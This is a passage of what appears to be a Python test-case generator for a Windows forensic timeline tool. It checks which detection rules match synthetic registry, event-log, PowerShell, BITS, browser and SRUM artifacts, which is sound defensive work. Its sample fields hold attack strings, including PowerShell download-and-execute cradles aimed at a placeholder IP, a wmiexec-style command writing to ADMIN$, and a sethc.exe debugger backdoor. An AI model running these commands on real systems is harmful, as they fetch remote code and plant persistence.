case("NTUSER Run key", hive("Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce"), ["persistence.autostart_registry_key"])
case("SOFTWARE Wow6432Node Run key", hive("WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\Run"), ["persistence.autostart_registry_key"])
case("IFEO subkey", hive("Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\sethc.exe"),
     ["persistence.autostart_registry_subkey"], ["persistence.autostart_registry_key"], "a subkey of IFEO, matched by the subkey rule only")
case("IFEO key itself", hive("Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options"), ["persistence.autostart_registry_subkey"])
case("RunOnceEx entry subkey", hive("Microsoft\\Windows\\CurrentVersion\\RunOnceEx\\0001"), ["persistence.autostart_registry_subkey"])
case("Winlogon Notify subkey (NTUSER)", hive("Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\Notify\\evil"),
     ["persistence.autostart_registry_subkey"])
case("Winlogon key", hive("Microsoft\\Windows NT\\CurrentVersion\\Winlogon"), ["persistence.autostart_registry_key"],
     ["persistence.autostart_registry_subkey"], "the Winlogon key itself is not Notify")
case("Winlogon GPExtensions subkey", hive("Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\GPExtensions\\{0ACDD40C-75AC-47ab-BAA0-BF6DE7E7FE63}"), [],
     ["persistence.autostart_registry_key", "persistence.autostart_registry_subkey"], "Group Policy extension registrations (seen in the pinned regipy SOFTWARE hive)")
case("User Shell Folders key (NTUSER)", hive("Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\User Shell Folders"), ["persistence.autostart_registry_key"])
case("Run key subkey", hive("Microsoft\\Windows\\CurrentVersion\\Run\\Sub"), [], ["persistence.autostart_registry_key"],
     "Windows runs the values of Run, not its subkeys")
case("IFEO-like key name", hive("Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options Backup\\x.exe"), [],
     ["persistence.autostart_registry_subkey"])
case("CurrentVersion key itself", hive("Microsoft\\Windows\\CurrentVersion"), [], ["persistence.autostart_registry_key"], "parent of Run")
case("RunMRU key", hive("Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU"), [], ["persistence.autostart_registry_key"])
case("Key named like Run under another vendor", hive("Contoso\\Microsoft\\Windows\\CurrentVersion\\Runner"), [], ["persistence.autostart_registry_key"])
case("Run value", value_event("autostart_entry", "Microsoft\\Windows\\CurrentVersion\\Run",
                              {"location": "run", "name": "Updater", "command": "C:\\Users\\Public\\u.exe"}, "Updater"),
     ["persistence.autostart_registry_value"], ["persistence.autostart_registry_key"], "a value event on the Run key is not the key's own event")
case("IFEO Debugger value", value_event("autostart_entry", "Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\sethc.exe",
                                        {"location": "image_file_execution_options", "name": "Debugger", "command": "cmd.exe",
                                         "subkey": "sethc.exe"}, "Debugger"),
     ["persistence.autostart_registry_value"], ["persistence.autostart_registry_subkey"])
case("Service key", value_event("service", "ControlSet001\\Services\\Updater",
                                {"control_set": 1, "name": "Updater", "service_type": 16, "start_type": 2,
                                 "start_type_name": "SERVICE_AUTO_START", "image_path": "C:\\u.exe"},
                                hive_path="C/Windows/System32/config/SYSTEM"),
     ["persistence.service_registry"])
case("Service key's own last-write", hive("ControlSet001\\Services\\Updater"), [], ["persistence.service_registry"],
     "the key event is not the service event")
case("USB device", value_event("usb_device", "ControlSet001\\Enum\\USBSTOR\\Disk&Ven_X\\1&0", {"bus": "usbstor"},
                               hive_path="C/Windows/System32/config/SYSTEM"), [],
     ["persistence.service_registry", "persistence.autostart_registry_value"], "device history is in no pivot")
STARTUP = "C:\\Users\\bob\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\u.lnk"
case("Sysmon 11 in user Startup folder", evtx(SYSMON, 11, [("Image", "C:\\x.exe"), ("TargetFilename", STARTUP)]), ["persistence.startup_folder_sysmon"])
case("Sysmon 11 in all-users StartUp (case)", evtx(SYSMON, 11, [("TargetFilename",
     "C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\StartUp\\u.bat")]), ["persistence.startup_folder_sysmon"])
case("Sysmon 11 in Start Menu Programs (not Startup)", evtx(SYSMON, 11, [("TargetFilename",
     "C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\Contoso\\u.lnk")]), [], ["persistence.startup_folder_sysmon"])
case("Sysmon 23 file delete in Startup", evtx(SYSMON, 23, [("TargetFilename", STARTUP)]), [], ["persistence.startup_folder_sysmon"])
case("$MFT file in Startup", mft("\\Users\\bob\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\u.lnk"),
     ["persistence.startup_folder_mft"])
case("$MFT Startup folder itself", mft("\\Users\\bob\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup"), [],
     ["persistence.startup_folder_mft"], "the folder, not a file in it")
case("USN file in Startup", usn("\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\StartUp\\a.vbs"), ["persistence.startup_folder_usn"])
case("USN file in a Startup-like folder", usn("\\Users\\bob\\Start Menu\\Programs\\Startups\\a.vbs"), [], ["persistence.startup_folder_usn"])

STARTUP_LNK = "C/Users/bob/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/u.lnk"
case("LNK collected from a Startup folder", lnk(STARTUP_LNK), ["persistence.startup_folder_lnk"])
case("LNK in the all-users StartUp folder (case)", lnk("C/ProgramData/Microsoft/Windows/Start Menu/Programs/StartUp/u.lnk"),
     ["persistence.startup_folder_lnk"])
case("Startup LNK's tracker UUID time", lnk(STARTUP_LNK, kind="tracker_created"), [], ["persistence.startup_folder_lnk"],
     "one row per shortcut: its header times, not the UUID or shell item times")
case("LNK under Recent, pointing at a Startup folder file", lnk("C/Users/bob/AppData/Roaming/Microsoft/Windows/Recent/u.lnk",
     path="C:\\Users\\bob\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\u.lnk"), [],
     ["persistence.startup_folder_lnk"], "the shortcut is not in the folder; only its target is")

# ---------------- lateral movement ----------------
case("RCM 1149", evtx(RCM, 1149, userdata=[("Param1", "alice"), ("Param2", "EXAMPLE"), ("Param3", "203.0.113.5")]),
     ["lateral_movement.rdp_connection"])
case("RCM 261 listener received a connection", evtx(RCM, 261, userdata=[("listenerName", "RDP-Tcp")]), ["lateral_movement.rdp_connection"])
case("RCM 1136", evtx(RCM, 1136, []), [], ["lateral_movement.rdp_connection"])
case("1149 from another provider", evtx(("Contoso", "Application"), 1149, []), [], ["lateral_movement.rdp_connection"])
for eid in (21, 22, 23, 24, 25):
    case("LSM %d" % eid, evtx(LSM, eid, userdata=[("User", "EXAMPLE\\alice"), ("SessionID", "2"), ("Address", "10.0.0.5")]),
         ["lateral_movement.rdp_session"])
case("LSM 41 session start notification", evtx(LSM, 41, userdata=[("User", "x")]), [], ["lateral_movement.rdp_session"])
case("System 22 from UserModePowerService", evtx(("Microsoft-Windows-UserModePowerService", "System"), 22, []), [],
     ["lateral_movement.rdp_session"], "same ID in System (seen in the pinned system.evtx)")
case("System 25 from Kernel-Boot", evtx(("Microsoft-Windows-Kernel-Boot", "System"), 25, []), [],
     ["lateral_movement.rdp_session"], "same ID in System (seen in the pinned system.evtx)")
case("5140 ADMIN$ accessed", evtx(SEC, 5140, [("SubjectUserName", "admin"), ("IpAddress", "10.0.0.9"), ("ShareName", "\\\\*\\ADMIN$")]),
     ["lateral_movement.share_access"])
case("5142 share added", evtx(SEC, 5142, [("ShareName", "\\\\*\\WMI_SHARE")]), [], ["lateral_movement.share_access"])
case("5145 ADMIN$ PSEXESVC.exe", evtx(SEC, 5145, [("ShareName", "\\\\*\\ADMIN$"), ("RelativeTargetName", "PSEXESVC.exe"), ("IpAddress", "10.0.0.9")]),
     ["lateral_movement.admin_share_object"])
case("5145 C$ lower case", evtx(SEC, 5145, [("ShareName", "\\\\*\\c$"), ("RelativeTargetName", "Windows\\Temp\\x.bat")]),
     ["lateral_movement.admin_share_object"])
case("5145 IPC$ PSEXESVC stdin pipe", evtx(SEC, 5145, [("ShareName", "\\\\*\\IPC$"), ("RelativeTargetName", "PSEXESVC-WKS7-4242-stdin")]),
     ["lateral_movement.psexec_pipe"], ["lateral_movement.admin_share_object"], "IPC$ is not an admin file share")
case("5145 IPC$ winreg", evtx(SEC, 5145, [("ShareName", "\\\\*\\IPC$"), ("RelativeTargetName", "winreg")]), [],
     ["lateral_movement.psexec_pipe", "lateral_movement.admin_share_object"], "IPC$ named pipe of another service")
case("5145 PSEXESVC.exe on ADMIN$ is not the pipe", evtx(SEC, 5145, [("ShareName", "\\\\*\\ADMIN$"), ("RelativeTargetName", "PSEXESVC.exe")]),
     ["lateral_movement.admin_share_object"], ["lateral_movement.psexec_pipe"], "the pipe rule needs IPC$")
case("5145 share named FINADMIN$", evtx(SEC, 5145, [("ShareName", "\\\\*\\FINADMIN$"), ("RelativeTargetName", "a.xlsx")]), [],
     ["lateral_movement.admin_share_object"], "path_suffix needs the whole share name")
case("5145 share named ABC$", evtx(SEC, 5145, [("ShareName", "\\\\*\\ABC$")]), [], ["lateral_movement.admin_share_object"])
case("5140 C$ is not 5145", evtx(SEC, 5140, [("ShareName", "\\\\*\\C$")]), ["lateral_movement.share_access"],
     ["lateral_movement.admin_share_object"], "5140 has its own rule")
W4688 = [("NewProcessName", "C:\\Windows\\System32\\cmd.exe"), ("CommandLine", "cmd.exe /Q /c whoami 1> \\\\127.0.0.1\\ADMIN$\\__1"),
         ("ParentProcessName", "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe"), ("SubjectUserName", "admin")]
case("4688 child of WmiPrvSE", evtx(SEC, 4688, W4688), ["execution.process_created_security", "lateral_movement.wmi_child_process_security"])
case("4688 WmiPrvSE itself", evtx(SEC, 4688, [("NewProcessName", "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe"),
     ("ParentProcessName", "C:\\Windows\\System32\\svchost.exe")]), ["execution.process_created_security"],
     ["lateral_movement.wmi_child_process_security"], "the provider host itself, not a child")
case("4688 parent named NotWmiPrvSE.exe", evtx(SEC, 4688, [("NewProcessName", "C:\\a.exe"), ("ParentProcessName", "C:\\x\\NotWmiPrvSE.exe")]),
     ["execution.process_created_security"], ["lateral_movement.wmi_child_process_security"], "path_suffix needs a whole file name")
case("4688 old format without ParentProcessName", evtx(SEC, 4688, [("NewProcessName", "C:\\Windows\\System32\\cmd.exe"),
     ("ProcessId", "0x5c4")]), ["execution.process_created_security"], ["lateral_movement.wmi_child_process_security"],
     "Windows 7 / 2008 R2 records have no parent name")
case("Sysmon 1 child of WmiPrvSE", evtx(SYSMON, 1, [("Image", "C:\\Windows\\System32\\cmd.exe"),
     ("ParentImage", "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe")]), ["execution.process_created_sysmon", "lateral_movement.wmi_child_process_sysmon"])
case("Sysmon 1 WmiPrvSE started", evtx(SYSMON, 1, [("Image", "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe"),
     ("ParentImage", "C:\\Windows\\System32\\svchost.exe")]), ["execution.process_created_sysmon"], ["lateral_movement.wmi_child_process_sysmon"])
case("4688 child of WinRsHost", evtx(SEC, 4688, [("NewProcessName", "C:\\Windows\\System32\\cmd.exe"),
     ("ParentProcessName", "C:\\Windows\\System32\\WinrsHost.exe")]), ["execution.process_created_security", "lateral_movement.winrs_process_security"])
case("4688 WinRsHost itself", evtx(SEC, 4688, [("NewProcessName", "C:\\Windows\\System32\\winrshost.exe"),
     ("ParentProcessName", "C:\\Windows\\System32\\svchost.exe")]), ["execution.process_created_security"], ["lateral_movement.winrs_process_security"])
case("Sysmon 1 child of WinRsHost", evtx(SYSMON, 1, [("Image", "C:\\Windows\\System32\\ipconfig.exe"),
     ("ParentImage", "C:\\Windows\\System32\\winrshost.exe")]), ["execution.process_created_sysmon", "lateral_movement.winrs_process_sysmon"])
case("Sysmon 1 child of winrshost.exe.bak", evtx(SYSMON, 1, [("Image", "C:\\a.exe"), ("ParentImage", "C:\\t\\winrshost.exe.bak")]),
     ["execution.process_created_sysmon"], ["lateral_movement.winrs_process_sysmon"])
case("WinRM 169 user authenticated", evtx(WINRM, 169, userdata=[("username", "EXAMPLE\\admin"), ("authenticationMechanism", "Kerberos")]),
     ["lateral_movement.winrm_log"])
case("WinRM 91 shell created", evtx(WINRM, 91, []), ["lateral_movement.winrm_log"])
case("WinRM provider in another channel", evtx(("Microsoft-Windows-WinRM", "Microsoft-Windows-WinRM/Analytic"), 169, []), [],
     ["lateral_movement.winrm_log"], "only the Operational log")
case("Event 169 in the RDP core log", evtx(("Microsoft-Windows-RemoteDesktopServices-RdpCoreTS",
     "Microsoft-Windows-RemoteDesktopServices-RdpCoreTS/Operational"), 169, []), [], ["lateral_movement.winrm_log"],
     "same ID in RdpCoreTS (seen in a pinned sample)")

# ---------------- PowerShell ----------------
SB = [("MessageNumber", "1"), ("MessageTotal", "1"), ("ScriptBlockText", "IEX (New-Object Net.WebClient).DownloadString('http://x')"),
      ("ScriptBlockId", "37f6d110-cfdf-4118-8748-17638e258531"), ("Path", "")]
case("4104 Windows PowerShell", evtx(PS, 4104, SB), ["powershell.script_block"])
case("4104 PowerShell 7", evtx(PSCORE, 4104, SB), ["powershell.script_block"])
case("Application 4104 from Winlogon", evtx(WINLOGON_APP, 4104, unnamed=["x"]), [], ["powershell.script_block"],
     "same ID in the Application log (seen in the pinned Application.evtx)")
case("4105 script block start", evtx(PS, 4105, [("ScriptBlockId", "x")]), [], ["powershell.script_block"])
case("4103 module logging", evtx(PS, 4103, [("ContextInfo", "Host Application = powershell.exe"), ("UserData", ""), ("Payload", "CommandInvocation(Get-Item)")]),
     ["powershell.module_logging"])
case("40961 console starting", evtx(PS, 40961, []), [], ["powershell.module_logging", "powershell.script_block"])
case("Windows PowerShell 400", evtx(PSCLASSIC, 400, unnamed=["Available", "None", "HostName=ConsoleHost"]), ["powershell.classic_log"])
case("Windows PowerShell 800", evtx(PSCLASSIC, 800, unnamed=["$x = 1", "DetailSequence=1", "CommandInvocation(New-Item)"]), ["powershell.classic_log"])
case("PowerShell provider name in another log", evtx(("PowerShell", "Application"), 400, unnamed=["x"]), [], ["powershell.classic_log"])
case("Windows PowerShell log, other provider", evtx(("PowerShell-Fake", "Windows PowerShell"), 400, unnamed=["x"]), [], ["powershell.classic_log"])
case("4688 powershell.exe", evtx(SEC, 4688, [("NewProcessName", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"),
     ("CommandLine", "powershell -enc AAA"), ("ParentProcessName", "C:\\Windows\\explorer.exe")]),
     ["execution.process_created_security", "powershell.process_created_security"])
case("4688 pwsh.exe upper case", evtx(SEC, 4688, [("NewProcessName", "C:\\PROGRAM FILES\\POWERSHELL\\7\\PWSH.EXE")]),
     ["execution.process_created_security", "powershell.process_created_security"])
case("4688 powershell.exe.config is not powershell", evtx(SEC, 4688, [("NewProcessName", "C:\\x\\powershell.exe.config")]),
     ["execution.process_created_security"], ["powershell.process_created_security"])
case("4688 notpowershell.exe", evtx(SEC, 4688, [("NewProcessName", "C:\\x\\notpowershell.exe")]),
     ["execution.process_created_security"], ["powershell.process_created_security"], "path_suffix needs a whole file name")
case("4688 cmd with powershell in the command line", evtx(SEC, 4688, [("NewProcessName", "C:\\Windows\\System32\\cmd.exe"),
     ("CommandLine", "cmd /c powershell.exe -c x")]), ["execution.process_created_security"], ["powershell.process_created_security"],
     "the rule matches the image, not the command line")
case("Sysmon 1 powershell_ise", evtx(SYSMON, 1, [("Image", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell_ise.exe")]),
     ["execution.process_created_sysmon", "powershell.process_created_sysmon"])
case("Sysmon 1 powershell parent only", evtx(SYSMON, 1, [("Image", "C:\\Windows\\System32\\whoami.exe"),
     ("ParentImage", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe")]), ["execution.process_created_sysmon"],
     ["powershell.process_created_sysmon"], "child of PowerShell, not PowerShell")
case("Sysmon 7 image loaded powershell.exe", evtx(SYSMON, 7, [("Image", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe")]), [],
     ["powershell.process_created_sysmon"], "event 7 is image load")

case("Transcript command start with a prompt line", transcript(), ["powershell.transcript_command"])
case("Transcript start (no invocation header)", transcript(kind="transcript_start", prompts=("PS C:\\> iex (iwr http://198.51.100.7/a)",)),
     ["powershell.transcript_command"])
case("Transcript end", transcript(kind="transcript_end"), [], ["powershell.transcript_command"], "the end marker runs no command")
case("Transcript file in USN", usn("\\Users\\alice\\Documents\\PowerShell_transcript.WKS7.x.20260102030405.txt"), [],
     ["powershell.transcript_command"], "a file-system record of the transcript is not its content")

# ---------------- network ----------------
WFP = [("ProcessID", "4"), ("Application", "System"), ("Direction", "%%14592"), ("SourceAddress", "10.0.0.9"), ("SourcePort", "445"),
       ("DestAddress", "10.0.0.7"), ("DestPort", "51000"), ("Protocol", "6")]
case("5156 permitted", evtx(SEC, 5156, WFP), ["network.wfp_connection_permitted"])
case("5157 blocked", evtx(SEC, 5157, WFP), ["network.wfp_connection_blocked"])
case("5158 bind", evtx(SEC, 5158, WFP[:5]), [], ["network.wfp_connection_permitted", "network.wfp_connection_blocked"], "bind, not a connection")
case("5152 packet dropped", evtx(SEC, 5152, WFP), [], ["network.wfp_connection_blocked"])
case("Sysmon 3 connection", evtx(SYSMON, 3, [("Image", "C:\\x.exe"), ("Protocol", "tcp"), ("Initiated", "true"), ("DestinationIp", "198.51.100.7"),
     ("DestinationPort", "443")]), ["network.sysmon_connection"])
case("Event 3 in Bits-Client", evtx(BITS, 3, [("jobTitle", "x")]), [], ["network.sysmon_connection", "network.bits_transfer"],
     "BITS 3 (job created) is neither a Sysmon connection nor a transfer")
case("Sysmon 22 DNS query", evtx(SYSMON, 22, [("QueryName", "example.test"), ("QueryStatus", "0"), ("Image", "C:\\x.exe")]), ["network.sysmon_dns_query"])
case("DNS-Client 1014 timeout", evtx(("Microsoft-Windows-DNS-Client", "System"), 1014, [("QueryName", "x")]), [], ["network.sysmon_dns_query"])
case("BITS 59 transfer started", evtx(BITS, 59, [("name", "backdoor"), ("url", "http://198.51.100.7/a.exe"), ("bytesTotal", "1")]),
     ["network.bits_transfer"])
case("BITS 60 transfer stopped", evtx(BITS, 60, [("name", "backdoor"), ("url", "http://198.51.100.7/a.exe"), ("hr", "0")]), ["network.bits_transfer"])
case("BITS 61 transfer error", evtx(BITS, 61, [("url", "http://x")]), [], ["network.bits_transfer"])
case("Firewall log DROP", fwlog(), ["network.firewall_log_connection"])
case("Firewall log ALLOW with pid", fwlog("ALLOW", pid="4"), ["network.firewall_log_connection"])
case("5156 for the same connection", evtx(SEC, 5156, WFP), ["network.wfp_connection_permitted"], ["network.firewall_log_connection"],
     "the Filtering Platform audit event is its own rule, not a firewall log line")
case("Chrome download started", browser("chromium_history", "download_started", CHROME_DL, CHROME_REL, "downloads",
     "Chromium downloads.start_time"), ["network.browser_download_chromium"])
case("Chrome download (pre-27 schema: url and full_path)", browser("chromium_history", "download_started",
     {"record": "download", "id": 1, "url": "http://198.51.100.7/a.exe", "full_path": "C:\\x\\a.exe", "total_bytes": 10, "state": 1},
     "06_Browser/bob/Chrome/Default/History", "downloads", "Chromium downloads.start_time (time_t, schema before 27)"),
     ["network.browser_download_chromium"])
case("Chrome download finished", browser("chromium_history", "download_finished", CHROME_DL, CHROME_REL, "downloads",
     "Chromium downloads.end_time"), [], ["network.browser_download_chromium"],
     "the same download's end time; one pivot row per download, at its start")
case("Chrome visit with a DOWNLOAD transition", browser("chromium_history", "page_visited",
     {"record": "visit", "url": "https://198.51.100.7/tool.exe", "transition_core_name": "DOWNLOAD"}, CHROME_REL, "visits",
     "Chromium visits.visit_time"), [], ["network.browser_download_chromium"], "a page visit, not a row of the downloads table")
case("Firefox download started (annotation)", browser("firefox_places", "download_started", FF_DL, FF_REL, "moz_annos",
     "Firefox downloads/destinationFileURI annotation dateAdded"), ["network.browser_download_firefox"])
case("Firefox download finished (metaData endTime)", browser("firefox_places", "download_finished", FF_DL, FF_REL, "moz_annos",
     "Firefox downloads/metaData endTime"), [], ["network.browser_download_firefox"],
     "the same download's end; one pivot row per download, at its start")
case("Firefox page visit of the download URL", browser("firefox_places", "page_visited",
     {"record": "visit", "url": "https://198.51.100.7/tool.exe", "visit_type_name": "DOWNLOAD"}, FF_REL, "moz_historyvisits",
     "Firefox moz_historyvisits.visit_date"), [], ["network.browser_download_firefox"], "a history visit, not the download annotation")
case("Firefox legacy downloads.sqlite row", browser("firefox_downloads", "download_started", FF_LEGACY, FF_LEGACY_REL, "moz_downloads",
     "Firefox downloads.sqlite startTime"), ["network.browser_download_firefox_legacy"])
case("Firefox legacy download end", browser("firefox_downloads", "download_finished", FF_LEGACY, FF_LEGACY_REL, "moz_downloads",
     "Firefox downloads.sqlite endTime"), [], ["network.browser_download_firefox_legacy"], "the same download's end time")
case("Chrome download kind in a Firefox places row", browser("firefox_places", "download_started", CHROME_DL, FF_REL, "moz_annos",
     "Firefox downloads/destinationFileURI annotation dateAdded"), ["network.browser_download_firefox"], ["network.browser_download_chromium"],
     "rules key on the artifact, so a Chromium-shaped body under firefox_places is only the Firefox rule")
case("SRUM network usage record", srum("network_usage", "recorded", {"InterfaceLuid": SRUM_LUID, "L2ProfileId": 0, "L2ProfileFlags": 0,
     "BytesSent": 4096, "BytesRecvd": 1048576}, SRUM_NET, "SRUM TimeStamp"), ["network.srum_network_usage"])
case("SRUM network connection start", srum("network_connectivity", "ConnectStartTime", {"InterfaceLuid": SRUM_LUID, "L2ProfileId": 0,
     "ConnectedTime": 3613, "ConnectStartTime": 134116992000000000, "L2ProfileFlags": 0,
     "ConnectStartTime_utc": "2026-01-01T00:00:00.0000000Z"}, SRUM_CONN, "SRUM ConnectStartTime"), ["network.srum_network_connectivity"])
case("SRUM network connectivity record time", srum("network_connectivity", "recorded", {"InterfaceLuid": SRUM_LUID, "L2ProfileId": 0,
     "ConnectedTime": 3613, "ConnectStartTime": 134116992000000000, "L2ProfileFlags": 0}, SRUM_CONN, "SRUM TimeStamp"), [],
     ["network.srum_network_connectivity"], "the same record's recording time; one pivot row per connection, at its start")
case("SRUM application resource usage record", srum("app_resource_usage", "recorded", {"ForegroundCycleTime": 1, "BackgroundCycleTime": 2,
     "ForegroundBytesRead": 3, "ForegroundBytesWritten": 4}, SRUM_APP, "SRUM TimeStamp"), [], ["network.srum_network_usage"],
     "CPU and disk use of the same application, not network use; and no execution rule (docs/srum.md)")
case("SRUDB.dat in USN", usn("\\Windows\\System32\\sru\\SRUDB.dat", ("DATA_EXTEND",)), [],
     ["network.srum_network_usage", "network.srum_network_connectivity"], "a file-system record of the database is not its content")

if __name__ == "__main__":
    # bytes, so the output is UTF-8 with \n line ends on every platform
    import sys

    sys.stdout.buffer.write(
        "".join(json.dumps(c, ensure_ascii=False, sort_keys=False) + "\n" for c in CASES).encode("utf-8")
    )
